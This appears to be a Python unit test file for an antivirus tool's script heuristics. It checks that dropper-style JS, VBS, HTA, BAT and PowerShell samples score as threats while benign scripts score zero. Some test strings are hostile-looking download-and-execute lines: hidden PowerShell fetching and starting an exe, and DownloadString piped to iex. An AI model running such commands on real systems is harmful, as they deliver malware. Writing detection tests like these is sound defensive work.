"""Эвристики скриптов (aiav.core.scripts): сочетания признаков ловят вредоносное и не трогают обычное."""
import tests  # noqa: F401  обвязка: папка данных — временная (A13)
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from aiav.core import scan, scripts, signature


def weight(ext, text):
    return sum(w for w, _ in scripts.script_rules(ext, text))


class ScriptRulesTests(unittest.TestCase):
    def test_wsh_dropper_in_js_is_a_threat(self):
        text = 'var s = new ActiveXObject("WScript.Shell"); s.Run("powershell -c calc", 0);'
        self.assertGreaterEqual(weight(".js", text), 6)

    def test_web_page_script_with_activex_fallback_is_left_alone(self):
        text = ('define(["module"], function (m) { var x = new ActiveXObject("Msxml2.XMLHTTP"); '
                'document.title = "a"; module.exports = x; });')
        self.assertEqual(weight(".js", text), 0)

    def test_ordinary_node_script_is_left_alone(self):
        text = 'const fs = require("fs");\nfs.readFileSync("a.txt");\nconsole.log(eval("1+1"));\n'
        self.assertEqual(weight(".js", text), 0)

    def test_vbs_that_runs_powershell_is_a_threat(self):
        text = 'Set s = CreateObject("WScript.Shell")\ns.Run "powershell -w hidden -c iwr http://x/a.exe", 0\n'
        self.assertGreaterEqual(weight(".vbs", text), 6)

    def test_plain_admin_vbs_is_left_alone(self):
        text = 'Set o = GetObject("winmgmts:\\\\.\\root\\cimv2")\nWScript.Echo "disks: " & o.ExecQuery("select * from Win32_LogicalDisk").Count\n'
        self.assertEqual(weight(".vbs", text), 0)

    def test_hta_with_code_is_a_threat_and_bare_hta_is_suspicious(self):
        self.assertGreaterEqual(weight(".hta", '<script>new ActiveXObject("WScript.Shell").Run("cmd /c x")</script>'), 6)
        self.assertEqual(weight(".hta", "<html><body>hello</body></html>"), 3)

    def test_bat_downloader_is_a_threat(self):
        text = "@echo off\npowershell -w hidden -c \"iwr http://x/a.exe -o %temp%\\a.exe; start-process %temp%\\a.exe\"\n"
        self.assertGreaterEqual(weight(".bat", text), 6)

    def test_build_bat_is_left_alone(self):
        text = "@echo off\nsetlocal\nif not exist build mkdir build\npowershell -NoProfile -File build.ps1\ngoto :eof\n"
        self.assertEqual(weight(".bat", text), 0)

    def test_ps1_hidden_download_is_a_threat(self):
        text = "powershell -WindowStyle Hidden; $d = (New-Object Net.WebClient).DownloadString('http://x'); iex $d"
        self.assertGreaterEqual(weight(".ps1", text), 6)

    def test_other_extensions_have_no_script_rules(self):
        self.assertEqual(scripts.script_rules(".txt", "WScript.Shell powershell"), [])


class SignedScriptTests(unittest.TestCase):
    TEXT = 'Set s = CreateObject("WScript.Shell")\ns.Run "powershell -c $env:temp\\x.ps1", 0\n'

    def _scan(self, signed):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "tool.vbs"
            p.write_text(self.TEXT, encoding="utf-8")
            with patch.object(signature, "signature_info", return_value={"signed": signed, "kind": "catalog", "signer": ""}):
                return scan.scan_file(p)

    def test_unsigned_script_is_judged(self):
        self.assertEqual(self._scan(False)["level"], "threat")

    def test_catalog_signed_script_is_not_judged_by_heuristics(self):
        self.assertEqual(self._scan(True)["level"], "clean")


if __name__ == "__main__":
    unittest.main()
